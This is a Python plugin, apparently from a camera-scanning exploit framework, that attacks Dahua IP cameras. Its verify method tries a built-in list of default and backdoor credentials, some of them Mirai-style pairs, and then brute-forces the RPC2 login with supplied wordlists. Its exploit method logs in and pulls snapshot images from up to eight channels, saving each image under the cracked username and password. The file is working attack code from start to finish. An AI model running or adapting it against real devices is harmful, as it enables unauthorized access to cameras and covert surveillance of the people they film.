"""Dahua Hardcoded Credential Bypass"""
import requests
import json
from requests.auth import HTTPDigestAuth

from loguru import logger

from .base import POCTemplate


class DahuaHardcoded(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = config.product['dahua']
        self.product_version = ''
        self.ref = "https://www.dahuasecurity.com/support/cybersecurity/details/498"
        self.level = POCTemplate.level.high
        self.desc = """
        Dahua cameras with hardcoded/backdoor credentials.
        Some Dahua firmware versions contain hardcoded accounts.
        """
        # Known hardcoded credentials for Dahua
        self.hardcoded_creds = [
            ('admin', 'admin'),
            ('admin', 'admin888'),
            ('admin', 'admin123'),
            ('root', 'root'),
            ('root', 'root123'),
            ('default', 'default'),
            ('888888', '888888'),
            ('666666', '666666'),
            ('admin', 'vizxv'),
            ('admin', 'xc3511'),
        ]

    def verify(self, ip, port=80):
        # Try hardcoded credentials
        for user, password in self.hardcoded_creds:
            try:
                # Dahua RPC login
                login_data = {
                    "method": "global.login",
                    "params": {
                        "UserName": user,
                        "Password": password,
                        "ClientType": "Web3.0"
                    },
                    "id": 1
                }
                r = self.session.post(
                    url=f"http://{ip}:{port}/RPC2",
                    json=login_data,
                    timeout=self.config.timeout,
                    verify=False
                )

                if r.status_code == 200:
                    resp = json.loads(r.text)
                    if 'result' in resp and 'Session' in resp.get('result', {}):
                        session_id = resp['result']['Session']

                        # Verify access by getting device info
                        verify_data = {
                            "method": "system.getDeviceGeneralInfo",
                            "params": {},
                            "id": 2,
                            "session": session_id
                        }
                        r2 = self.session.post(
                            url=f"http://{ip}:{port}/RPC2",
                            json=verify_data,
                            timeout=self.config.timeout,
                            verify=False
                        )

                        if r2.status_code == 200 and 'result' in r2.text:
                            return ip, str(port), self.product, str(user), str(password), self.name

            except Exception as e:
                logger.debug(f"Dahua hardcoded check error: {e}")

        # Also try with config.users and config.passwords
        for user in self.config.users:
            for password in self.config.passwords:
                try:
                    login_data = {
                        "method": "global.login",
                        "params": {
                            "UserName": user,
                            "Password": password,
                            "ClientType": "Web3.0"
                        },
                        "id": 1
                    }
                    r = self.session.post(
                        url=f"http://{ip}:{port}/RPC2",
                        json=login_data,
                        timeout=self.config.timeout,
                        verify=False
                    )

                    if r.status_code == 200:
                        resp = json.loads(r.text)
                        if 'result' in resp and 'Session' in resp.get('result', {}):
                            return ip, str(port), self.product, str(user), str(password), self.name

                except Exception as e:
                    logger.debug(f"Dahua credential check error: {e}")

        return None

    def exploit(self, results):
        ip, port, product, user, password, vul = results
        # Capture snapshots from multiple channels
        channels = [1, 2, 3, 4, 5, 6, 7, 8]
        res_list = []
        for channel in channels:
            # Try multiple snapshot URL patterns
            urls = [
                f"http://{ip}:{port}/cgi-bin/snapshot.cgi?channel={channel}",
                f"http://{ip}:{port}/cgi-bin/currentpic.jpg?channel={channel}",
                f"http://{ip}:{port}/cgi-bin/snapshot.cgi?channel={channel}&subtype=0",
            ]
            for url in urls:
                img_file_name = f"{ip}-{port}-dahua-ch{channel}-{user}-{password}.jpg"
                if self._snapshot(url, img_file_name, auth=HTTPDigestAuth(user, password)):
                    res_list.append(1)
                    break
        return sum(res_list)


POCTemplate.register_poc(DahuaHardcoded)
